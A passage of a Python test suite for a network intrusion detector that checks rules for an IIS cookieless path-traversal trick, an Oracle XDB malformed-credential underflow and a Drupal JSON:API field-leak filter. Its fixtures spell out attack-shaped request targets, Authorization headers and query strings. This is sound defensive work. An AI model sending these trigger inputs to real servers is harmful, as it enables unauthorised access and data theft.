        codes = [f.code for f in _y3_fire(target)]
        check(f"Y3/Y3b are exclusive for {target!r}", len(codes) == 1)
    # decoding runs exactly once
    check("Y3b: a doubly-encoded query mark does not form the shape",
          not _y3_fire(b"/(S(x))/a/..%253Fq"))
    check("Y3b: a doubly-encoded token does not form the shape",
          not _y3_fire(b"/%2528S%2528x%2529%2529/a/..?q"))
    # a target with no escapes is never re-judged as encoded
    check("Y3b: a plain negative stays silent on the encoded leg",
          not _y3_fire(b"/a/b/..?q"))


def test_y3b_exchange_context():
    """Gate G3: Exchange context must reach a ROOT-application request."""
    enc = Y3B_POSITIVES["encoded_query"]
    check("Y3b: high with no Exchange context at all",
          _y3_fire(enc, exchange=hw.ExchangeWatch())[0].severity == hw.HIGH)
    # by route, on the request itself
    got = _y3_fire(b"/owa/(S(x))/a/..%3Fq", exchange=hw.ExchangeWatch())
    check("Y3b: an /owa route raises it to critical",
          got and got[0].severity == hw.CRITICAL
          and got[0].evidence["exchange_context"] == "route")
    check("Y3b: and records the worker-crash risk",
          got and got[0].evidence.get("exchange_worker_crash_risk") is True)
    # by server, for a root-application request with no /owa anywhere
    w = hw.ExchangeWatch()
    w.mark("203.0.113.5", "response_header", 10.0)
    got = _y3_fire(enc, exchange=w, now=20.0)
    check("G3: a root-application request inherits Exchange from the server",
          got and got[0].severity == hw.CRITICAL
          and got[0].evidence["exchange_context"] == "response_header")
    check("G3: and the path really has no Exchange route in it",
          not hw.exchange_route_match(enc))
    # a different server does not
    w2 = hw.ExchangeWatch()
    w2.mark("203.0.113.99", "route", 10.0)
    check("G3: another server's mark does not leak",
          _y3_fire(enc, exchange=w2, now=20.0)[0].severity == hw.HIGH)
    # the literal leg is critical either way, and never annotated as crash
    got = _y3_fire(b"/owa/(S(x))/a/..?q", exchange=hw.ExchangeWatch())
    check("Y3: the literal leg is critical without Exchange context",
          got and got[0].severity == hw.CRITICAL
          and "exchange_worker_crash_risk" not in got[0].evidence)
    # Exchange context never creates a finding
    check("G3: Exchange context alone fires nothing",
          not _y3_fire(b"/owa/auth/logon.aspx", exchange=w))


def test_exchange_watch_state():
    R = hw.exchange_route_match
    for p, want in ((b"/owa", True), (b"/owa/", True),
                    (b"/OWA/auth/logon.aspx", True), (b"/ecp/x", True),
                    (b"/autodiscover/autodiscover.xml", True),
                    (b"/ews/exchange.asmx", True), (b"/mapi/emsmdb", True),
                    (b"/microsoft-server-activesync", True),
                    (b"\\owa\\x", True), (b"/owa2", False),
                    (b"/owning/x", False), (b"/app/owa", False),
                    (b"/x?p=/owa", False), (b"/", False)):
        check(f"exchange_route_match({p!r}) == {want}", R(p) == want)
    w = hw.ExchangeWatch(ttl=100.0, cap=3)
    w.mark("10.0.0.1", "route", 10.0)
    check("ExchangeWatch: inside the TTL", w.seen("10.0.0.1", 50.0) == "route")
    check("ExchangeWatch: expired past the TTL",
          w.seen("10.0.0.1", 500.0) is None)
    check("ExchangeWatch: unknown server", w.seen("10.0.0.2", 11.0) is None)
    w.mark("10.0.0.1", "response_header", 60.0)
    check("ExchangeWatch: a response header outranks a route",
          w.seen("10.0.0.1", 70.0) == "response_header")
    for i in range(4):
        w.mark(f"10.1.0.{i}", "route", 10.0)
    check("ExchangeWatch: capped", len(w.servers) == 3)
    w2 = hw.ExchangeWatch()
    w2.mark("2001:0db8:0000:0000:0000:0000:0000:0005", "route", 1.0)
    check("ExchangeWatch: IPv6 is canonicalised to one entry",
          w2.seen("2001:db8::5", 2.0) == "route" and len(w2.servers) == 1)
    check("ExchangeWatch: default TTL is 7 days",
          hw.ExchangeWatch().ttl == 7 * 86400.0)
    M = hw.exchange_response_marker

    def resp_with(name):
        m = hw.ParsedMessage(kind="response")
        m.status = 200
        m.headers = [(name, b"v")]
        return m
    for name in (b"X-FEServer", b"x-owa-version", b"X-DiagInfo",
                 b"X-CalculatedBETarget"):
        check(f"exchange_response_marker({name!r}) found",
              M(resp_with(name)) == name.lower().decode())
    check("exchange_response_marker: an ordinary header is not one",
          M(resp_with(b"Server")) is None)


def test_y3_response_annotations():
    """The two response-side annotations, kept where they keep their sense."""
    W = hw.IisPathEqWatch
    F = W.file_of
    for t, want in ((b"/(S(x))/a/secret.js/..?q", b"secret.js"),
                    (b"/secret.js", b"secret.js"),
                    (b"/SECRET.JS", b"secret.js"),
                    (b"/a/b/..", b"b"), (b"/a/./..?x", b"a"),
                    (b"/..", b""), (b"/", b""),
                    (b"\\a\\b.ashx\\..?q", b"b.ashx")):
        check(f"file_of({t!r}) == {want!r}", F(t) == want)
    w = W()
    w.mark_denied("10.0.0.1", b"/secret.js", 100.0)
    check("prior_login_redirect: inside 120 s",
          w.denied_recently("10.0.0.1", b"/(S(x))/a/secret.js/..?q", 200.0))
    check("prior_login_redirect: outside 120 s",
          not w.denied_recently("10.0.0.1",
                                b"/(S(x))/a/secret.js/..?q", 300.0))
    check("prior_login_redirect: a different file does not match",
          not w.denied_recently("10.0.0.1",
                                b"/(S(x))/a/other.js/..?q", 150.0))
    check("prior_login_redirect: a different client does not match",
          not w.denied_recently("10.0.0.2",
                                b"/(S(x))/a/secret.js/..?q", 150.0))
    check("prior_login_redirect: the window is 120 s",
          hw.PRIOR_LOGIN_WINDOW == 120.0)
    check("prior_login_redirect: the statuses are 302, 401 and 403",
          W.LOGIN_STATUSES == (302, 401, 403))
    w.mark_stale("10.0.0.9", 10.0)
    check("stale_path_error: recorded per server",
          w.stale_seen("10.0.0.9", 1000.0))
    check("stale_path_error: another server is unaffected",
          not w.stale_seen("10.0.0.8", 20.0))
    S = hw.stale_path_body

    def resp(status, body, kind="response"):
        raw = (b"HTTP/1.1 " + str(status).encode() + b" X\r\nContent-Length: "
               + str(len(body)).encode() + b"\r\n\r\n" + body)
        m = hw.ParsedMessage(kind=kind)
        m.status = status
        m.body_offset = raw.index(b"\r\n\r\n") + 4
        return m, raw
    # The reported path is the PRE-BACKUP one with the dots already
    # removed, so the tell is '/?' inside it - which is what CyberOK's
    # response-side rule matches, and not the '..?' this test first guessed.
    m, raw = resp(500, b"'/(S(x))/a/?q' is not a valid virtual path.")
    check("stale_path_body: a 500 naming a stale virtual path", S(raw, m))
    m, raw = resp(200, b"'/(S(x))/a/?q' is not a valid virtual path.")
    check("stale_path_body: only a 500 counts", not S(raw, m))
    m, raw = resp(500, b"Virtual path '/(S(x))/a/?q' is invalid.")
    check("stale_path_body: the generic wording also counts", S(raw, m))
    m, raw = resp(500, b"Virtual path '/(S(x))/a/..?q' is not valid.")
    check("stale_path_body: a path still holding '..' is not the tell",
          not S(raw, m))
    m, raw = resp(500, b"Server Error in '/' Application.")
    check("stale_path_body: an ordinary 500 is not the tell", not S(raw, m))
    m, raw = resp(500, b"Virtual path '/app/default.aspx' is not valid.")
    check("stale_path_body: a virtual path with no query mark is not it",
          not S(raw, m))
    # end to end: the annotations ride later findings for that server
    w2 = hw.HttpWatch()
    src, dst = "198.51.100.31", "203.0.113.31"
    w2.feed("q", src, dst, 80,
            b"GET /(S(x))/a/..?q HTTP/1.1\r\nHost: i\r\n"
            b"Content-Length: 0\r\n\r\n", True, now=10.0)
    body = b"'/(S(x))/a/?q' is not a valid virtual path."
    w2.feed("q", src, dst, 80,
            b"HTTP/1.1 500 Internal Server Error\r\nContent-Length: "
            + str(len(body)).encode() + b"\r\n\r\n" + body, False, now=11.0)
    got = [f for f in w2.feed("r", "198.51.100.32", dst, 80,
                              b"GET /(S(y))/b/..?z HTTP/1.1\r\nHost: i\r\n"
                              b"Content-Length: 0\r\n\r\n", True, now=20.0)
           if f.code == "HTTP-025"]
    check("stale_path_error: carried on that server's next finding",
          got and got[0].evidence.get("stale_path_error") is True)


def test_y3_nemesiis_coexistence():
    """Decision 1: both findings, cross-linked, two different patches."""
    w = hw.HttpWatch()
    src, dst = "198.51.100.41", "203.0.113.41"
    both = (b"/(S(aaaaaaaaaaaaaaaaaaaaaaaa))/x/.../%E2%80%A8p/..?q")
    got = {f.code: f for f in w.feed("z", src, dst, 80,
                                     b"GET " + both + b" HTTP/1.1\r\n"
                                     b"Host: i\r\nContent-Length: 0\r\n\r\n",
                                     True, now=1.0)}
    check("Y1+Y3: both findings are emitted",
          "HTTP-023" in got and "HTTP-025" in got)
    check("Y1+Y3: each names the other",
          got["HTTP-025"].evidence.get("also_nemesiis") == "HTTP-023"
          and got["HTTP-023"].evidence.get("also_iis_patheq") == "HTTP-025")
    check("Y1+Y3: the finding says the patches differ",
          "2026-12-10 Windows update"
          in got["HTTP-025"].evidence.get("separate_patch", ""))
    check("Y1+Y3: neither is downgraded by the other",
          got["HTTP-023"].severity == hw.CRITICAL
          and got["HTTP-025"].severity == hw.CRITICAL)
    # and a Y3-only request carries no cross-link
    w2 = hw.HttpWatch()
    got = [f for f in w2.feed("y", src, dst, 80,
                              b"GET /(S(x))/a/..?q HTTP/1.1\r\nHost: i\r\n"
                              b"Content-Length: 0\r\n\r\n", True, now=1.0)
           if f.code == "HTTP-025"]
    check("Y3 alone: no cross-link annotation",
          got and "also_nemesiis" not in got[0].evidence)


def test_y3_h2c():
    for name, target in Y3_POSITIVES.items():
        got = _y3_h2(target)
        check(f"Y3 {name} over h2c: fires critical",
              [f.code for f in got] == ["HTTP-025"]
              and got[0].severity == hw.CRITICAL)
    for name, target in Y3_NEGATIVES.items():
        check(f"Y3 {name} over h2c: silent", not _y3_h2(target))
    for name, target in Y3B_POSITIVES.items():
        got = _y3_h2(target)
        check(f"Y3b {name} over h2c: fires high",
              [f.code for f in got] == ["HTTP-026"]
              and got[0].severity == hw.HIGH)
    # Exchange context works on the h2c leg too
    w = hw.ExchangeWatch()
    w.mark("203.0.113.5", "route", 0.0)
    got = _y3_h2(Y3B_POSITIVES["encoded_query"], exchange=w)
    check("Y3b over h2c: Exchange context raises it to critical",
          got and got[0].severity == hw.CRITICAL)


def test_y3_registry_and_catalog():
    r25 = hw.FINDING_REGISTRY["HTTP-025"]
    r26 = hw.FINDING_REGISTRY["HTTP-026"]
    check("Y3 registry: name, tier B, critical, exact",
          r25.name == "iis_cookieless_dotdot_query" and r25.tier == "B"
          and r25.severity == hw.CRITICAL and r25.confidence == hw.EXACT)
    check("Y3b registry: name, tier B, high, exact",
          r26.name == "iis_cookieless_dotdot_query_encoded"
          and r26.tier == "B" and r26.severity == hw.HIGH
          and r26.confidence == hw.EXACT)
    check("both are attack-class", {"HTTP-025", "HTTP-026"}
          <= hw.ATTACK_CODES)
    check("Y3b splits its dedup slot by severity, like the other two",
          "HTTP-026" in hw.SEVERITY_SPLIT_CODES)
    c = hw.CVE_CATALOG["CVE-2026-105519"]
    check("CVE-2026-105519: 8.1 and the CNA base vector",
          c["score"] == 8.1
          and c["vector"] == "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H")
    check("CVE-2026-105519: CWE-41", c["cwe"] == "CWE-41")
    check("CVE-2026-105519: KEV with the catalog's own dates",
          c["kev"] and c["kev_added"] == "2026-12-10"
          and c["kev_due"] == "2026-12-13")
    check("CVE-2026-105519: ransomware Unknown is recorded as False, "
          "and the note says so",
          c["kev_ransomware"] is False and "not a" in c["note"])
    check("CVE-2026-105519: the note records the NVD lag",
          "NVD had not enriched" in c["note"])
    check("CVE-2026-105519: the note names both patch levels",
          "20348.6019" in c["note"] and "2026-12-08 .NET update" in c["note"])
    check("CVE-2026-105519: the note states IIS was not run",
          "IIS was not run" in c["note"])


# ---------------------------------------------------------------------------
# Oracle XDB tier (Z1 HTTP-131, Z2 HTTP-132) - CVE-2026-127507.
# ---------------------------------------------------------------------------
import struct as _struct


def _tns_connect(connect_data: bytes) -> bytes:
    off = 58
    pkt = bytearray(off + len(connect_data))
    pkt[0:2] = _struct.pack("!H", len(pkt))
    pkt[2:4] = b"\x00\x00"
    pkt[4] = 1
    pkt[24:26] = _struct.pack("!H", len(connect_data))
    pkt[26:28] = _struct.pack("!H", off)
    pkt[off:off + len(connect_data)] = connect_data
    return bytes(pkt)


def _tns_data(http: bytes) -> bytes:
    body = _struct.pack("!H", 0) + http
    return _struct.pack("!HHBBH", 10 + len(http), 0, 6, 0, 0) + body


# Z1 grammar fixtures: (credential-after-scheme, expected sub-shape or None)
Z1_MATCH = [
    (b'":credential', "empty_quoted"),            # the demonstrated trigger
    (b'":', "empty_quoted"),
    (b'"A:credential', "unterminated_quoted"),    # same missing-close invariant
    (b'"scott:tiger', "unterminated_quoted"),
]
Z1_NOMATCH = [
    b'"A":credential',        # legitimate aws: both quotes
    b'"scott":sig',
    b'"":credential',         # closed empty username -> length 0, not -1
    b'""',                    # closed empty, no colon
    b'AKID:signature',        # S3 AWS style: no opening quote
    b'AWS4-HMAC-SHA256 x',    # SigV4: no opening quote
    b'',
    b'"nocolon',              # opening quote, no colon at all
    b'"a"',                   # quoted, closed, no colon
]


def test_z1_grammar():
    for cred, want in Z1_MATCH:
        got = hw.oracle_xdb_auth_match(cred)
        check(f"Z1 grammar: {cred!r} -> {want}",
              got is not None and got["shape"] == want)
    for cred in Z1_NOMATCH:
        check(f"Z1 grammar: {cred!r} does not match",
              hw.oracle_xdb_auth_match(cred) is None)
    # the colon offset is recorded and is where the ':' sits
    g = hw.oracle_xdb_auth_match(b'":x')
    check("Z1 grammar: colon offset recorded", g["colon_offset"] == 1)
    g = hw.oracle_xdb_auth_match(b'"abc:x')
    check("Z1 grammar: colon offset for the unterminated case",
          g["colon_offset"] == 4)


def _z1_req(cred_header: bytes, port=8080):
    w = hw.HttpWatch()
    rq = (b"GET /xdb HTTP/1.1\r\nHost: db\r\n" + cred_header + b"\r\n\r\n")
    return w.feed("z", "10.0.0.1", "10.0.0.2", port, rq, True, now=1.0)


def test_z1_over_http():
    out = _z1_req(b"Authorization: aws \":deadbeef")
    f = [x for x in out if x.code == "HTTP-131"]
    check("Z1: fires on a plain-HTTP aws header", len(f) == 1)
    check("Z1: high, shape confidence",
          f[0].severity == hw.HIGH and f[0].confidence == hw.SHAPE)
    check("Z1: carries the CVE", "CVE-2026-127507" in f[0].cves)
    check("Z1: scheme and sub-shape recorded, transport http",
          f[0].evidence["scheme"] == "aws"
          and f[0].evidence["quoted_username_shape"] == "empty_quoted"
          and f[0].evidence["transport"] == "http")
    # scheme case-insensitive (confirmed on Xint's page)
    for sch in (b"AWS", b"Aws", b"aWs"):
        out = _z1_req(b"Authorization: " + sch + b" \":x")
        check(f"Z1: scheme {sch!r} matches (case-insensitive)",
              "HTTP-131" in codes(out))
    # the credential is never logged
    out = _z1_req(b"Authorization: aws \":SECRETSIGNATURE")
    f = [x for x in out if x.code == "HTTP-131"][0]
    blob = repr(f.evidence).encode()
    check("Z1: the credential bytes are not logged",
          b"SECRETSIGNATURE" not in blob)


def test_z1_zero_fp():
    # a legitimate aws header fires nothing
    check("Z1: legitimate aws header silent",
          "HTTP-131" not in codes(_z1_req(b"Authorization: aws \"scott\":sig")))
    # real AWS auth schemes are silent (no opening quote)
    for h in (b"Authorization: AWS AKIDEXAMPLE:sig",
              b"Authorization: AWS4-HMAC-SHA256 Credential=AKID/x, Signature=ab"):
        check(f"Z1: real AWS scheme silent {h[:30]!r}",
              "HTTP-131" not in codes(_z1_req(h)))
    # Proxy-Authorization is also read
    check("Z1: Proxy-Authorization is read too",
          "HTTP-131" in codes(_z1_req(b"Proxy-Authorization: aws \":x")))


def test_z1_basic_variant():
    import base64
    tok = base64.b64encode(b'":x')          # decodes to the empty-quoted shape
    out = _z1_req(b"Authorization: Basic " + tok)
    f = [x for x in out if x.code == "HTTP-131"]
    check("Z1: Basic variant decodes then matches", len(f) == 1)
    check("Z1: Basic variant records scheme Basic",
          f[0].evidence["scheme"] == "Basic")
    # a legitimate Basic credential (user:pass, no leading quote) is silent
    ok = base64.b64encode(b"scott:tiger")
    check("Z1: ordinary Basic user:pass silent on Z1",
          "HTTP-131" not in codes(_z1_req(b"Authorization: Basic " + ok)))


def _z1_h2(cred_value, peer=("198.51.100.5", "203.0.113.5", 8080)):
    st = hw.H2ConnectionState("z1h2", synced=True, peer=peer)
    blk = b"".join(_hpack_literal(n, v) for n, v in [
        (b":method", b"GET"), (b":path", b"/xdb"), (b":scheme", b"http"),
        (b":authority", b"db"), (b"authorization", cred_value)])
    return [f for f in st.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                                           hw.FLAG_END_HEADERS, 1, blk)],
                               from_client=True, now=1.0)
            if f.code == "HTTP-131"]


def test_z1_over_h2c():
    # h2c carries the aws header identically; Z1 must fire on the decoded set
    got = _z1_h2(b'aws ":x')
    check("Z1 h2c: fires over decoded h2 headers", len(got) == 1)
    check("Z1 h2c: transport recorded h2c",
          got and got[0].evidence["transport"] == "h2c")
    check("Z1 h2c: a legit aws header is silent over h2c",
          not _z1_h2(b'aws "u":s'))


def test_z2_exposure():
    cd = (b"(DESCRIPTION=(CONNECT_DATA=(SERVICE_NAME=FREEXDB)"
          b"(PRESENTATION=HTTP)))")
    w = hw.HttpWatch()
    out = w.feed("t", "10.0.0.1", "10.0.0.2", 1521, _tns_connect(cd), True,
                 now=1.0)
    f = [x for x in out if x.code == "HTTP-132"]
    check("Z2: fires on a PRESENTATION=HTTP CONNECT", len(f) == 1)
    check("Z2: info, posture, no CVE claim",
          f[0].severity == hw.INFO and f[0].confidence == hw.POSTURE
          and not f[0].cves)
    check("Z2: both signals recorded",
          f[0].evidence.get("presentation") == "HTTP"
          and f[0].evidence.get("service_name") == "FREEXDB")
    # either signal alone suffices
    cd_svc = b"(CONNECT_DATA=(SERVICE_NAME=ORCLXDB)(PRESENTATION=TCP))"
    out = hw.HttpWatch().feed("t", "10.0.0.1", "10.0.0.2", 1521,
                              _tns_connect(cd_svc), True, now=1.0)
    check("Z2: an XDB service name alone fires", "HTTP-132" in codes(out))
    cd_pres = b"(CONNECT_DATA=(SERVICE_NAME=PROD)(PRESENTATION=HTTP))"
    out = hw.HttpWatch().feed("t", "10.0.0.1", "10.0.0.2", 1521,
                              _tns_connect(cd_pres), True, now=1.0)
    check("Z2: PRESENTATION=HTTP alone fires", "HTTP-132" in codes(out))


def test_z2_negatives():
    # PRESENTATION=HTTPS is the opaque path - not a match
    cd = b"(CONNECT_DATA=(SERVICE_NAME=PROD)(PRESENTATION=HTTPS))"
    out = hw.HttpWatch().feed("t", "10.0.0.1", "10.0.0.2", 1521,
                              _tns_connect(cd), True, now=1.0)
    check("Z2: PRESENTATION=HTTPS does not match (opaque path)",
          "HTTP-132" not in codes(out))
    # an ordinary database CONNECT with no XDB and no HTTP presentation
    cd = b"(DESCRIPTION=(CONNECT_DATA=(SERVICE_NAME=PROD)(PRESENTATION=TCP)))"
    out = hw.HttpWatch().feed("t", "10.0.0.1", "10.0.0.2", 1521,
                              _tns_connect(cd), True, now=1.0)
    check("Z2: an ordinary SQL*Net CONNECT is silent",
          "HTTP-132" not in codes(out))
    # a service name that merely contains XDB mid-token does not end in it
    cd = b"(CONNECT_DATA=(SERVICE_NAME=XDBREPORTS)(PRESENTATION=TCP))"
    out = hw.HttpWatch().feed("t", "10.0.0.1", "10.0.0.2", 1521,
                              _tns_connect(cd), True, now=1.0)
    check("Z2: a service name not ending XDB is silent",
          "HTTP-132" not in codes(out))


def test_z_tns_leg_reconstruction():
    # One flow: CONNECT then a DATA-wrapped malformed request.
    cd = b"(CONNECT_DATA=(SERVICE_NAME=FREEXDB)(PRESENTATION=HTTP))"
    w = hw.HttpWatch()
    out1 = w.feed("leg", "10.0.0.1", "10.0.0.2", 1521, _tns_connect(cd),
                  True, now=1.0)
    check("Z-leg: CONNECT gives Z2", "HTTP-132" in codes(out1))
    http = b"GET /xdb HTTP/1.1\r\nHost: db\r\nAuthorization: aws \":x\r\n\r\n"
    out2 = w.feed("leg", "10.0.0.1", "10.0.0.2", 1521, _tns_data(http),
                  True, now=1.0)
    f = [x for x in out2 if x.code == "HTTP-131"]
    check("Z-leg: DATA-wrapped request gives Z1", len(f) == 1)
    check("Z-leg: Z1 transport recorded as tns-xdb",
          f[0].evidence["transport"] == "tns-xdb")
    # DATA split across two segments still reconstructs
    w2 = hw.HttpWatch()
    w2.feed("s", "10.0.0.1", "10.0.0.2", 1521, _tns_connect(cd), True, now=1.0)
    blob = _tns_data(http)
    w2.feed("s", "10.0.0.1", "10.0.0.2", 1521, blob[:20], True, now=1.0)
    out = w2.feed("s", "10.0.0.1", "10.0.0.2", 1521, blob[20:], True, now=1.0)
    check("Z-leg: a CONNECT/DATA split across segments still fires Z1",
          "HTTP-131" in codes(out))
    # a legit DATA-wrapped request fires nothing
    w3 = hw.HttpWatch()
    w3.feed("ok", "10.0.0.1", "10.0.0.2", 1521, _tns_connect(cd), True, now=1.0)
    okhttp = b"GET /xdb HTTP/1.1\r\nHost: db\r\nAuthorization: aws \"u\":s\r\n\r\n"
    out = w3.feed("ok", "10.0.0.1", "10.0.0.2", 1521, _tns_data(okhttp),
                  True, now=1.0)
    check("Z-leg: a legit DATA-wrapped aws request is silent on Z1",
          "HTTP-131" not in codes(out))


def test_z_classify_and_framer():
    # a TNS CONNECT classifies as tns, not http1
    cd = b"(CONNECT_DATA=(SERVICE_NAME=FREEXDB)(PRESENTATION=HTTP))"
    check("classify: a CONNECT is tns",
          hw.classify(_tns_connect(cd), True) == "tns")
    # an HTTP request on 1521 is still http1 (byte-based, not port-based)
    check("classify: an HTTP request is http1 even on the DB port",
          hw.classify(b"GET / HTTP/1.1\r\n", True) == "http1")
    check("classify: random bytes are neither",
          hw.classify(b"\x00\x01\x02\x03garbage", True) is None)
    # take_tns_packet waits for a whole packet and then peels exactly one
    pkt = _tns_connect(cd)
    buf = bytearray(pkt[:10])
    check("framer: a partial packet is not taken", hw.take_tns_packet(buf) is None)
    buf = bytearray(pkt + pkt)
    t, p, n = hw.take_tns_packet(buf)
    check("framer: one whole packet peeled",
          t == 1 and n == len(pkt) and len(p) == len(pkt))
    # a malformed length consumes one byte rather than wedging
    bad = bytearray(b"\x00\x02\x00\x00\x01\x00\x00\x00rest")
    r = hw.take_tns_packet(bad)
    check("framer: an impossible length skips one byte", r == (-1, b"", 1))
    # connect-data is read by the length/offset fields
    check("framer: connect-data extracted by its fields",
          hw.tns_connect_data(pkt) == cd)


def test_z_registry_and_catalog():
    r1 = hw.FINDING_REGISTRY["HTTP-131"]
    r2 = hw.FINDING_REGISTRY["HTTP-132"]
    check("Z1 registry: name, tier E, high, shape",
          r1.name == "oracle_xdb_auth_empty_quoted_user" and r1.tier == "E"
          and r1.severity == hw.HIGH and r1.confidence == hw.SHAPE
          and r1.cves == ("CVE-2026-127507",))
    check("Z2 registry: name, tier C, info, posture, no CVE",
          r2.name == "oracle_xdb_http_exposed" and r2.tier == "C"
          and r2.severity == hw.INFO and r2.confidence == hw.POSTURE
          and r2.cves == ())
    check("Z1 is attack-class, Z2 is not",
          "HTTP-131" in hw.ATTACK_CODES and "HTTP-132" not in hw.ATTACK_CODES)
    check("Z2 is server-scoped posture", "HTTP-132" in hw.POSTURE_DEDUP_CODES)
    c = hw.CVE_CATALOG["CVE-2026-127507"]
    check("CVE-2026-127507: 9.8 and the base vector",
          c["score"] == 9.8
          and c["vector"] == "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H")
    check("CVE-2026-127507: CWE-191 integer underflow", c["cwe"] == "CWE-191")
    check("CVE-2026-127507: not in KEV at the recorded read",
          c["kev"] is False)
    check("CVE-2026-127507: the note records the KEV read and no exploitation",
          "catalogVersion 2026.12.16" in c["note"]
          and "no known exploitation" in c["note"])
    check("CVE-2026-127507: the note records the PoC was not fetched",
          "deliberately not fetched" in c["note"])
    check("CVE-2026-127507: the note states Oracle was not run",
          "could not run in this sandbox" in c["note"]
          and "No exploit, trigger or proof-of-concept" in c["note"])
    check("CVE-2026-127507: the note names the fixed releases",
          "19.33" in c["note"] and "23.26.4" in c["note"]
          and "CPU465" in c["note"])


def test_z1_survives_dedup():
    # Z1 is attack-class: the first fires, repeats are rate-limited, and a
    # different client is a fresh key.
    w = hw.HttpWatch()
    rq = b"GET /xdb HTTP/1.1\r\nHost: db\r\nAuthorization: aws \":x\r\n\r\n"
    first = w.feed("a", "10.0.0.1", "10.0.0.2", 8080, rq, True, now=1.0)
    check("Z1 dedup: first fires", "HTTP-131" in codes(first))
    again = w.feed("a", "10.0.0.1", "10.0.0.2", 8080, rq, True, now=2.0)
    check("Z1 dedup: the immediate repeat is suppressed",
          "HTTP-131" not in codes(again))
    other = w.feed("b", "10.0.0.9", "10.0.0.2", 8080, rq, True, now=2.0)
    check("Z1 dedup: a different client is a fresh key",
          "HTTP-131" in codes(other))


# ---------------------------------------------------------------------------
# Drupal JSON:API tier (D7 HTTP-133, D8 HTTP-134) - SA-CORE-2026-020.
# Every path-position expectation here was measured by executing Drupal's own
# Query/Filter.php and Query/Sort.php (oracles/drupal_jsonapi/path_positions.php).
# ---------------------------------------------------------------------------

# (query string, expected (carrier, path) pairs) - the oracle's own answers.
D7_POSITIONS = [
    ("filter[uid.target_id.entity.name]=x",
     [("filter", "uid.target_id.entity.name")]),
    ("filter[0][condition][path]=uid.target_id.entity.mail"
     "&filter[0][condition][value]=a",
     [("filter", "uid.target_id.entity.mail")]),
    ("sort=uid.target_id.entity.mail",
     [("sort", "uid.target_id.entity.mail")]),
    ("sort[s1][path]=field_tags.target_revision_id.foo",
     [("sort", "field_tags.target_revision_id.foo")]),
    ("sort=uid.target_id.entity.name,-created",
     [("sort", "uid.target_id.entity.name"), ("sort", "created")]),
    ("filter[uid.target_id]=5", [("filter", "uid.target_id")]),
    ("filter[uid.entity.name]=x", [("filter", "uid.entity.name")]),
    ("sort=-created", [("sort", "created")]),
    # groups carry no path at all
    ("filter[label][group][conjunction]=OR", []),
    # an explicit top-level path WINS over the filter id
    ("filter[uid.target_id.entity.name][value]=x"
     "&filter[uid.target_id.entity.name][path]=created",
     [("filter", "created")]),
    # ... but a nested condition path does NOT, when a top-level value is set
    ("filter[K.target_id.x][value]=v&filter[K.target_id.x][condition][path]=safe",
     [("filter", "K.target_id.x")]),
    # without a value the resolver is never reached
    ("filter[K.target_id.x][path]=safe", []),
    ("filter[K.target_id.x][operator]=%3D", []),
    ("filter[K.target_id.x][condition][value]=x", []),
]


def test_d7_path_positions():
    for qs, want in D7_POSITIONS:
        got = hw.jsonapi_query_paths(("/jsonapi/node/a?" + qs).encode())
        check(f"D7 positions: {qs[:52]}", sorted(got) == sorted(want))


def test_d7_continuation_grammar():
    # fires: the column is not the last part
    for p in ("uid.target_id.entity.name", "a.target_revision_id.b",
              "a.b.target_id.c.d", "uid.target_id.entity"):
        check(f"D7 grammar: {p} continues past a column",
              hw.jsonapi_column_continuation(p) is not None)
    # silent: the column is last, absent, or only a prefix of a real field
    for p in ("uid.target_id", "uid.entity.name", "created", "title",
              "a.target_idx.b", "a.target_id_x.b", "target_id",
              "a.b.target_revision_idx"):
        check(f"D7 grammar: {p} is legitimate",
              hw.jsonapi_column_continuation(p) is None)


def test_d7_severity_annotation():
    hit = hw.jsonapi_column_continuation("uid.target_id.entity.mail")
    check("D7 severity: entity + mail is sensitive",
          hw._jsonapi_sensitive_leaf(hit["tail"]) == "mail")
    for p, leaf in (("uid.target_id.entity.pass", "pass"),
                    ("uid.target_id.entity.init", "init")):
        h = hw.jsonapi_column_continuation(p)
        check(f"D7 severity: {leaf} is sensitive",
              hw._jsonapi_sensitive_leaf(h["tail"]) == leaf)
    # the entity hop is required: a bare column continuation is not critical
    h = hw.jsonapi_column_continuation("uid.target_id.mail")
    check("D7 severity: no entity hop is not critical",
          hw._jsonapi_sensitive_leaf(h["tail"]) is None)
    h = hw.jsonapi_column_continuation("uid.target_id.entity.name")
    check("D7 severity: an ordinary leaf is not critical",
          hw._jsonapi_sensitive_leaf(h["tail"]) is None)


def test_d7_base_path_gate():
    for t in (b"/jsonapi", b"/jsonapi/", b"/jsonapi/node/article",
              b"/jsonapi?filter[a]=1"):
        check(f"D7 gate: {t.decode()} is under the base",
              hw.jsonapi_under_base(t))
    for t in (b"/jsonapix/node", b"/api/jsonapi/node", b"/node",
              b"/?x=/jsonapi", b"/JSONAPI/node", b""):
        check(f"D7 gate: {t.decode()!r} is not under the base",
              not hw.jsonapi_under_base(t))
    # a site that moved jsonapi.base_path is covered by config
    check("D7 gate: a configured base is honoured",
          hw.jsonapi_under_base(b"/api/node", base=b"/api"))


def test_d7_over_http():
    w = hw.HttpWatch()
    out = _d_req(w, b"/jsonapi/node/article?filter[uid.target_id.entity.name]=x",
                 fid="d7a")
    f = _only(out, "HTTP-133")
    check("D7 http: fires", len(f) == 1)
    check("D7 http: high by default", f and f[0].severity == hw.HIGH)
    check("D7 http: records the carrier and column",
          f and f[0].evidence["carrier"] == "filter"
          and f[0].evidence["column"] == "target_id")
    check("D7 http: does not log the filter value",
          f and "x" not in f[0].evidence.get("continues_with", "")
          and "value" not in f[0].evidence)
    # the legitimate traversal stays silent on the same host
    w2 = hw.HttpWatch()
    out2 = _d_req(w2, b"/jsonapi/node/article?filter[uid.entity.name]=x",
                  fid="d7b")
    check("D7 http: the legitimate entity traversal is silent",
          "HTTP-133" not in codes(out2))


def test_d7_critical_escalation():
    w = hw.HttpWatch()
    out = _d_req(w, b"/jsonapi/node/article?sort=uid.target_id.entity.mail",
                 fid="d7c")
    f = _only(out, "HTTP-133")
    check("D7 critical: a user-sensitive leaf escalates",
          f and f[0].severity == hw.CRITICAL)
    check("D7 critical: the leaf is recorded",
          f and f[0].evidence.get("sensitive_leaf") == "mail")


def test_d7_needs_no_drupal_fingerprint():
    # No arming response: D7 must still fire, like the WordPress tier.
    w = hw.HttpWatch()
    out = _d_req(w, b"/jsonapi/node/a?filter[uid.target_id.entity.name]=x",
                 fid="d7nofp")
    check("D7: fires with no installed-Drupal evidence at all",
